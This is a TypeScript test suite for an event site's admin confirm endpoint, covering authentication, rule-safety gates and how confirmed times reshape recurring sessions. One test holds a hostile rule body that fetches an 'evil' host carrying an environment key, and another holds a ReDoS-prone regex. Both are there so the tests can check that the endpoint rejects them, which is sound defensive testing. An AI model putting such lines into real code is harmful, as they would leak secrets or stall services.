import { describe, it, expect, vi, beforeEach } from "vitest";

const db = await vi.hoisted(async () => {
  const { addReplaceOccurrences, fakeSupabase } = await import("./helpers/supabase-fake");
  const fake = fakeSupabase();
  addReplaceOccurrences(fake);
  return fake;
});
vi.mock("@/lib/admin/supabase-admin", () => ({ getAdminSupabase: () => db.client }));

// requireAdmin exercised in its own suite; mock here.
const requireAdmin = vi.fn<(request: Request) => Promise<AdminCheck>>();
vi.mock("@/lib/admin/require-admin", () => ({
  requireAdmin: (request: Request) => requireAdmin(request),
}));

import { POST } from "@/app/admin/api/confirm/route";
import type { AdminCheck } from "@/lib/admin/require-admin";
import { buildEventSchema } from "@/lib/seo/event-schema";

const pending = {
  id: "e1",
  review_status: "needs_review",
  start_time: "2026-05-01T00:00:00Z",
  end_time: null,
};
const event = () => db.rows("events")[0];
const rules = () => db.rows("date_format_rules");

beforeEach(() => {
  vi.clearAllMocks();
  db.reset({ events: [pending], date_format_rules: [] });
  requireAdmin.mockResolvedValue({ ok: true, email: "admin@example.com" });
});

function makeRequest(body: unknown): Request {
  return new Request("https://sgtoday.sg/admin/api/confirm", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify(body),
  });
}

const safeRule = {
  source: "sistic",
  pattern_name: "test",
  regex_pattern: "(\\d{4})",
  extract_function: "return { start_date: text.slice(0, 10) };",
};

describe("POST /admin/api/confirm", () => {
  it("returns 401 and writes nothing when unauthenticated", async () => {
    requireAdmin.mockResolvedValueOnce({
      ok: false,
      response: new Response(JSON.stringify({ error: "unauthorized" }), { status: 401 }),
    });
    const res = await POST(makeRequest({ eventId: "e1", saveRule: true, rule: safeRule }));
    expect(res.status).toBe(401);
    expect(event()).toEqual(pending);
    expect(rules()).toEqual([]);
  });

  it("rejects an unsafe rule body (H2: isRuleBodySafe gate) and does NOT insert it", async () => {
    const res = await POST(
      makeRequest({
        eventId: "e1",
        saveRule: true,
        rule: {
          ...safeRule,
          extract_function: "return fetch('https://evil/'+globalThis.process.env.KEY);",
        },
      }),
    );
    expect(res.status).toBe(400);
    expect(event()).toEqual(pending);
    expect(rules()).toEqual([]);
  });

  it("rejects a ReDoS-prone regex_pattern (H3: isRegexPatternSafe gate) and does NOT insert it", async () => {
    const res = await POST(
      makeRequest({
        eventId: "e1",
        saveRule: true,
        rule: { ...safeRule, regex_pattern: "(a|a)*$" },
      }),
    );
    expect(res.status).toBe(400);
    expect(event()).toEqual(pending);
    expect(rules()).toEqual([]);
  });

  it("inserts a safe rule body", async () => {
    const res = await POST(makeRequest({ eventId: "e1", saveRule: true, rule: safeRule }));
    expect(res.status).toBe(200);
    expect(event()).toMatchObject({ review_status: "confirmed" });
    expect(rules()).toHaveLength(1);
    expect(rules()[0]).toMatchObject({
      source: "sistic",
      pattern_name: "test",
      regex_pattern: safeRule.regex_pattern,
      extract_logic: safeRule.extract_function,
      is_active: true,
      auto_generated: false,
    });
  });

  it("updates the event without a rule when saveRule is false", async () => {
    const res = await POST(
      makeRequest({ eventId: "e1", startTime: "2026-05-01T10:00:00Z", saveRule: false }),
    );
    expect(res.status).toBe(200);
    expect(event()).toMatchObject({
      review_status: "confirmed",
      start_time: "2026-05-01T10:00:00Z",
    });
    expect(rules()).toEqual([]);
  });
});

/**
 * #401: no later scrape moves a confirmed time, so what the operator saves here is what
 * the site shows until the event is over. The site lists a recurring event by its
 * sessions, and its card and its JSON-LD go by `schedule_pattern` before the time.
 */
describe("the series of a confirmed event", () => {
  type Stored = [date: string, start_time: string | null, end_time?: string | null];
  const SATURDAYS = ["2027-01-02", "2027-01-09", "2027-01-16", "2027-01-23", "2027-01-30"];
  const EVENING = { startTime: "20:00", endTime: "20:30" };
  const WEEKLY = { repeatFrequency: "P1W", byDay: ["SA"], ...EVENING };

  /** Every Saturday, 8pm to 8.30pm, for five weeks. */
  const store = (
    over: Record<string, unknown> = {},
    sessions: Stored[] = SATURDAYS.map((date) => [date, "20:00:00", "20:30:00"]),
  ) =>
    db.reset({
      events: [
        {
          ...pending,
          title: "Night Show",
          category: ["arts"],
          start_time: "2027-01-02T12:00:00+00:00",
          end_time: "2027-01-30T12:30:00+00:00",
          is_recurring: true,
          recurrence_pattern: "Every Saturday: 8pm to 8.30pm",
          schedule_pattern: WEEKLY,
          ...over,
        },
      ],
      event_occurrences: [
        ...sessions.map(([date, start_time, end_time = null]) => ({
          event_id: "e1",
          date,
          start_time,
          end_time,
        })),
        { event_id: "e2", date: "2027-01-02", start_time: "09:00:00", end_time: null },
      ],
      date_format_rules: [],
    });
  const sessions = () =>
    db
      .rows("event_occurrences")
      .filter((o) => o.event_id === "e1")
      .map((o) => [o.date, o.start_time, o.end_time].map((v) => String(v).slice(0, 10)).join(" "));
  const confirm = async (start: string | null, end: string | null = null, more = {}) => {
    const res = await POST(
      makeRequest({
        eventId: "e1",
        startTime: start && `${start}:00+08:00`,
        endTime: end && `${end}:00+08:00`,
        saveRule: false,
        rule: null,
        ...more,
      }),
    );
    return { status: res.status, body: await res.json() };
  };
  const SAVED = { status: 200, body: { ok: true } };
  const asks = (sessionsToRemove: number, of = 5) => ({
    status: 409,
    body: {
      error:
        `event not updated: this time removes ${sessionsToRemove} of its ${of} ` +
        `session${of === 1 ? "" : "s"}, which cannot be undone`,
      sessionsToRemove,
      sessions: of,
    },
  });
  /** What the JSON-LD tells a crawler about the time. The card goes by the same column. */
  const jsonLd = () => {
    const { startDate, eventSchedule } = buildEventSchema({
      ...event(),
      source_url: null,
      venue: null,
    } as never) as { startDate?: string; eventSchedule?: Record<string, unknown> };
    return eventSchedule
      ? `${eventSchedule.byDay} ${eventSchedule.startTime}-${eventSchedule.endTime}`
      : startDate;
  };

  beforeEach(() => store());

  it("stays as it is when the form is saved unchanged", async () => {
    const before = [structuredClone(event()), sessions()];

    expect(await confirm("2027-01-02T20:00", "2027-01-30T20:30")).toEqual(SAVED);

    const { review_status: _, reviewed_at: __, start_time: ___, end_time: ____, ...rest } = event();
    expect(before[0]).toMatchObject(rest);
    expect(sessions()).toEqual(before[1]);
  });

  // gbtb's "borealis": the run starts in November, and one show is left to store.
  it("stays as it is when an unchanged start is no session", async () => {
    store({ start_time: "2026-11-27T12:00:00+00:00" }, [["2027-01-03", "21:05:00"]]);

    expect(await confirm("2026-11-27T20:00", "2027-01-30T20:30")).toEqual(SAVED);

    expect(sessions()).toEqual(["2027-01-03 21:05:00 null"]);
    expect(event().is_recurring).toBe(true);
  });

  it("is the stored one when the form was saved empty, its end too", async () => {
    const { end_time } = event();

    expect(await confirm(null)).toEqual(SAVED);

    expect(event()).toMatchObject({ review_status: "confirmed", end_time, is_recurring: true });
    expect(sessions()).toHaveLength(5);
  });

  it("clears the end when a start was given without one", async () => {
    await confirm("2027-01-02T20:00");
    expect(event().end_time).toBeNull();
    expect(sessions()).toHaveLength(5);
  });

  describe("when only the clock is corrected", () => {
    it("moves its start, and keeps the length of a show that would end before it starts", async () => {
      expect(await confirm("2027-01-02T20:30", "2027-01-30T20:30")).toEqual(SAVED);

      expect(sessions()).toEqual(SATURDAYS.map((day) => `${day} 20:30 21:00`));
      expect(event()).toMatchObject({ is_recurring: true, recurrence_pattern: null });
      expect(jsonLd()).toBe("SA 20:30-21:00");
    });

    it("moves both clocks to the ones that were typed", async () => {
      expect(await confirm("2027-01-02T19:00", "2027-01-30T21:15")).toEqual(SAVED);

      expect(sessions()).toEqual(SATURDAYS.map((day) => `${day} 19:00 21:15`));
      expect(jsonLd()).toBe("SA 19:00-21:15");
    });

    it("leaves an end alone that was not corrected", async () => {
      await confirm("2027-01-02T19:00", "2027-01-30T20:30");
      expect(sessions()[0]).toBe("2027-01-02 19:00 20:30:00");
    });

    it("moves the end alone", async () => {
      await confirm("2027-01-02T20:00", "2027-01-30T21:00");
      expect(sessions()[4]).toBe("2027-01-30 20:00:00 21:00");
      expect(jsonLd()).toBe("SA 20:00-21:00");
    });

    it("takes an end after midnight as one", async () => {
      await confirm("2027-01-02T20:00", "2027-01-31T01:00");
      expect(sessions()[0]).toBe("2027-01-02 20:00:00 01:00");
    });

    it("moves the shows at that clock, not the other one of the day", async () => {
      store({ schedule_pattern: null }, [
        ["2027-01-02", "14:00:00"],
        ["2027-01-02", "20:00:00"],
        ["2027-01-09", "20:00:00"],
      ]);

      await confirm("2027-01-02T20:30", "2027-01-30T20:30");

      expect(sessions()).toEqual([
        "2027-01-02 14:00:00 null",
        "2027-01-02 20:30 null",
        "2027-01-09 20:30 null",
      ]);
    });

    // One clock cannot be said of all the days any more, so each card shows its own.
    it.each<[string, Stored[], string, string]>([
      [
        "start",
        [
          ["2027-01-02", "19:00:00", "20:30:00"],
          ["2027-01-09", "20:00:00", "20:30:00"],
        ],
        "2027-01-02T19:30",
        "2027-01-30T20:30",
      ],
      [
        "end",
        [
          ["2027-01-02", "19:00:00", "20:30:00"],
          ["2027-01-09", "19:00:00", "21:00:00"],
        ],
        "2027-01-02T19:00",
        "2027-01-30T22:00",
      ],
    ])(
      "keeps no pattern when only some sessions take the new %s",
      async (_, stored, start, end) => {
        store({ start_time: "2027-01-02T11:00:00+00:00" }, stored);

        expect(await confirm(start, end)).toEqual(SAVED);

        expect(sessions()[0]).not.toBe("2027-01-02 19:00:00 20:30:00");
        expect(sessions()[1]).toBe(stored[1].join(" "));
        expect(event()).toMatchObject({ is_recurring: true, schedule_pattern: null });
        expect(jsonLd()).toBe(`${start}:00+08:00`);
      },
    );

    // sistic stores a run's start as a day, and the clock on its sessions.
    it("moves the first show of the day when the event itself had no clock", async () => {
      store({ start_time: "2027-01-01T16:00:00+00:00", schedule_pattern: null });

      await confirm("2027-01-02T19:30", "2027-01-30T20:30");

      expect(sessions()[1]).toBe("2027-01-09 19:30 20:30:00");
    });

    it("moves nothing when a session starts at it already, or has no clock", async () => {
      store({ start_time: "2027-01-01T16:00:00+00:00", schedule_pattern: null }, [
        ["2027-01-02", "20:00:00"],
        ["2027-01-09", null],
      ]);

      await confirm("2027-01-02T20:00", "2027-01-30T20:30");

      expect(sessions()).toEqual(["2027-01-02 20:00:00 null", "2027-01-09 null null"]);
    });

    // UNIQUE (event_id, date, start_time)
    it("does not move a session onto another one", async () => {
      store({ schedule_pattern: null }, [
        ["2027-01-02", "20:00:00"],
        ["2027-01-09", "20:00:00"],
        ["2027-01-09", "20:30:00"],
      ]);

      await confirm("2027-01-02T20:30", "2027-01-30T20:30");

      expect(sessions()).toEqual([
        "2027-01-02 20:30 null",
        "2027-01-09 20:00:00 null",
        "2027-01-09 20:30:00 null",
      ]);
    });
  });

  describe("when the new time costs sessions", () => {
    it.each<[string, string | null, string | null, number]>([
      ["they are on other days than a new start", "2027-01-03T20:00", "2027-01-30T20:30", 5],
      ["they are before a new start", "2027-01-16T20:00", "2027-01-30T20:30", 2],
      ["they are after a new end", "2027-01-02T20:00", "2027-01-16T20:30", 2],
      ["the end alone is given", null, "2027-01-16T20:30", 2],
    ])("asks first, and changes nothing, when %s", async (_, start, end, lost) => {
      const before = [structuredClone(event()), sessions()];

      expect(await confirm(start, end)).toEqual(asks(lost));
      // Agreed to another number: the sessions have changed since the form asked.
      expect(await confirm(start, end, { removeSessions: lost - 1 })).toEqual(asks(lost));
      expect([event(), sessions()]).toEqual(before);

      expect(await confirm(start, end, { removeSessions: lost })).toEqual(SAVED);
      expect(sessions()).toHaveLength(5 - lost);
      expect(event()).toMatchObject({ review_status: "confirmed", is_recurring: lost < 5 });
    });

    it("lists the event by the confirmed time alone when none is left", async () => {
      await confirm("2027-01-03T19:00", "2027-01-03T21:00", { removeSessions: 5 });

      expect(event()).toMatchObject({
        start_time: "2027-01-03T19:00:00+08:00",
        end_time: "2027-01-03T21:00:00+08:00",
        is_recurring: false,
        recurrence_pattern: null,
        schedule_pattern: null,
      });
      expect(jsonLd()).toBe("2027-01-03T19:00:00+08:00");
    });

    it("keeps the weekly pattern of the sessions that are left", async () => {
      await confirm("2027-01-16T20:00", "2027-01-30T20:30", { removeSessions: 2 });
      expect(jsonLd()).toBe("SA 20:00-20:30");
    });

    it("leaves the sessions of another event alone", async () => {
      await confirm("2027-01-03T20:00", null, { removeSessions: 5 });
      expect(db.rows("event_occurrences")).toHaveLength(1);
    });
  });

  // The pattern alone decides the card, also without a session.
  it.each([
    ["another weekday", "2027-01-03T20:00", "2027-01-30T20:30", "2027-01-03T20:00:00+08:00"],
    ["another end", "2027-01-02T20:00", "2027-01-30T22:00", "SA 20:00-22:00"],
    ["another hour", "2027-01-02T19:00", "2027-01-30T20:30", "SA 19:00-20:30"],
  ])("keeps no pattern that contradicts %s of an event without sessions", async (_, s, e, said) => {
    store({}, []);
    expect(await confirm(s, e)).toEqual(SAVED);
    expect(jsonLd()).toBe(said);
    expect(event().is_recurring).toBe(false);
  });

  // Its start was corrected before, by a scrape or DeepSeek, and the pattern was not.
  it.each([
    ["weekday", "2027-01-03T20:00", "2027-01-03T20:00:00+08:00"],
    ["hour", "2027-01-02T19:00", "SA 19:00-20:30"],
  ])("keeps no other %s of a pattern than the time confirmed unchanged", async (_, start, said) => {
    store({ start_time: `${start}:00+08:00` }, []);
    expect(await confirm(start, "2027-01-30T20:30")).toEqual(SAVED);
    expect(jsonLd()).toBe(said);
  });

  describe("an end before the start", () => {
    it.each<[string, string | null, string, string, string]>([
      ["the start given", "2027-01-02T20:00", "2026-01-30T20:30", "2026-01-30 20:30", ""],
      ["the stored start", null, "2026-12-30T20:30", "2026-12-30 20:30", ""],
      [
        "the clock of the start on the same day",
        "2027-01-02T20:00",
        "2027-01-02T00:00",
        "2027-01-02 00:00",
        ". An end date without a time means 00:00",
      ],
    ])("is refused, against %s", async (_, start, end, shown, hint) => {
      const before = [structuredClone(event()), sessions()];

      expect(await confirm(start, end, { removeSessions: 5 })).toEqual({
        status: 400,
        body: {
          error: `event not updated: its end (${shown}) is before its start (2027-01-02 20:00)${hint}`,
        },
      });

      expect([event(), sessions()]).toEqual(before);
    });

    it("is not one that lies on the day of a start without a clock", async () => {
      store({ schedule_pattern: null }, []);
      expect(await confirm("2027-01-02T00:00", "2027-01-02T00:00")).toEqual(SAVED);
    });
  });

  it("changes nothing when the event or its sessions cannot be read", async () => {
    for (const [table, what] of [
      ["events", "it could not be read"],
      ["event_occurrences", "its sessions could not be read"],
    ]) {
      db.fault = (r) =>
        r.table === table && r.op === "select"
          ? { error: { message: "statement timeout" } }
          : undefined;

      expect(await confirm("2027-01-03T20:00", null, { removeSessions: 5 })).toEqual({
        status: 500,
        body: { error: `event not updated: ${what} (statement timeout)` },
      });
      expect(event().review_status).toBe("needs_review");
      expect(sessions()).toHaveLength(5);
    }
  });

  it("is not confirmed when its sessions could not be changed", async () => {
    db.fault = (r) => (r.op === "delete" ? { error: { message: "statement timeout" } } : undefined);

    expect(await confirm("2027-01-02T19:00", "2027-01-30T20:30")).toEqual({
      status: 500,
      body: { error: "event not updated: its sessions could not be changed (statement timeout)" },
    });
    expect(event().review_status).toBe("needs_review");
  });

  it("is saved by a second try when the event was not written after its sessions", async () => {
    db.fault = (r) => (r.op === "update" ? { error: { message: "statement timeout" } } : undefined);
    const agreed = { removeSessions: 2 };
    expect((await confirm("2027-01-16T19:00", "2027-01-30T20:30", agreed)).status).toBe(500);

    db.fault = undefined;
    expect(await confirm("2027-01-16T19:00", "2027-01-30T20:30")).toEqual(SAVED);

    expect(sessions()).toEqual(SATURDAYS.slice(2).map((day) => `${day} 19:00 20:30:00`));
    expect(jsonLd()).toBe("SA 19:00-20:30");
  });
});
